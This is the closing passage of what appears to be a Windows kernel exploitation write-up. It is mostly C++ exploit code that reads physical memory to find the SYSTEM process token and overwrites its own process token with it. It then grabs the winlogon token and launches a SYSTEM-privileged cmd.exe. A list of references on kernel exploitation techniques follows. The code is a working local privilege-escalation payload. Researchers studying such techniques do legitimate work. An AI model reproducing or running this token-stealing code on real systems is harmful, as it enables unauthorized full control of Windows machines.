    uint64_t sys_ep_kva = psip_pa ? phys_read_u64(psip_pa) : 0;
    if (!sys_ep_kva) logf("sys_eproc unknown\n");
    else logf("sys_eproc: 0x%016llX\n", (unsigned long long)sys_ep_kva);

    HANDLE hMyTok = nullptr;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hMyTok);
    if (!hMyTok) { logf("OpenProcessToken failed\n"); return 1; }

    HANDLE hOurProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, GetCurrentProcessId());
    if (!hOurProc) { CloseHandle(hMyTok); logf("OpenProcess failed\n"); return 1; }

    HandleTable* ht = alloc_handle_table();
    if (!ht) { CloseHandle(hMyTok); CloseHandle(hOurProc); logf("alloc_handle_table failed\n"); return 1; }

    uint8_t tok_type = get_token_type_idx(ht, hMyTok);
    CloseHandle(hMyTok);
    if (!tok_type) { logf("token type_idx 0\n"); CloseHandle(hOurProc); VirtualFree(ht, 0, MEM_RELEASE); return 1; }

    uint64_t sys_tok_kva = get_pid4_token_kva(ht, tok_type);
    if (!sys_tok_kva) { logf("sys_token not found\n"); CloseHandle(hOurProc); VirtualFree(ht, 0, MEM_RELEASE); return 1; }
    logf("sys_token: 0x%016llX\n", (unsigned long long)sys_tok_kva);

    uint64_t our_ep_kva = get_our_eproc_kva(ht, hOurProc);
    CloseHandle(hOurProc);
    VirtualFree(ht, 0, MEM_RELEASE);
    if (!our_ep_kva) { logf("our_eproc failed\n"); return 1; }
    logf("our_eproc: 0x%016llX\n", (unsigned long long)our_ep_kva);

    uint64_t tok_pa = va_to_pa(our_ep_kva + tok_off);
    if (!tok_pa) { logf("va_to_pa(token) failed\n"); return 1; }

    uint64_t before = phys_read_u64(tok_pa);
    logf("token_pa: 0x%016llX  read: 0x%016llX\n",
           (unsigned long long)tok_pa, (unsigned long long)before);
    logf("writing: 0x%016llX\n", (unsigned long long)sys_tok_kva);

    if (!phys_write_u64(tok_pa, sys_tok_kva)) { logf("phys_write failed\n"); return 1; }
    logf("token written\n");

    CloseHandle(g_dev);
    g_dev = INVALID_HANDLE_VALUE;

    HANDLE hTok = get_winlogon_token();
    if (!hTok) { printf("get_winlogon_token failed\n"); return 1; }

    STARTUPINFOW si = {};
    si.cb = sizeof(si);
    si.lpDesktop = const_cast<wchar_t*>(L"WinSta0\\Default");
    PROCESS_INFORMATION pi = {};
    wchar_t cmd[] = L"cmd.exe /K whoami";

    if (!CreateProcessWithTokenW(hTok, 0, nullptr, cmd, CREATE_NEW_CONSOLE, nullptr, nullptr, &si, &pi)) {
        logf("CreateProcessWithTokenW failed: %lu\n", GetLastError());
        CloseHandle(hTok);
        return 1;
    }
    logf("shell pid: %lu\n", pi.dwProcessId);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(hTok);
    logf("done\n");
    if (g_log) fclose(g_log);
    return 0;
}
```

---

## References

- [Connor McGarr - Leveraging Page Table Entries for Windows Kernel Exploitation](https://connormcgarr.github.io/pte-overwrites/)
- [Connor McGarr - Token Stealing Payloads Revisited on Windows 10 x64 and Bypassing SMEP](https://connormcgarr.github.io/x64-Kernel-Shellcode-Revisited-and-SMEP-Bypass/)
- [Connor McGarr - Windows Kernel Exploitation - Arbitrary Overwrites (Write-What-Where)](https://connormcgarr.github.io/Kernel-Exploitation-2/)
- [Connor McGarr - Turning the Pages: Introduction to Memory Paging on Windows 10 x64](https://connormcgarr.github.io/paging/)
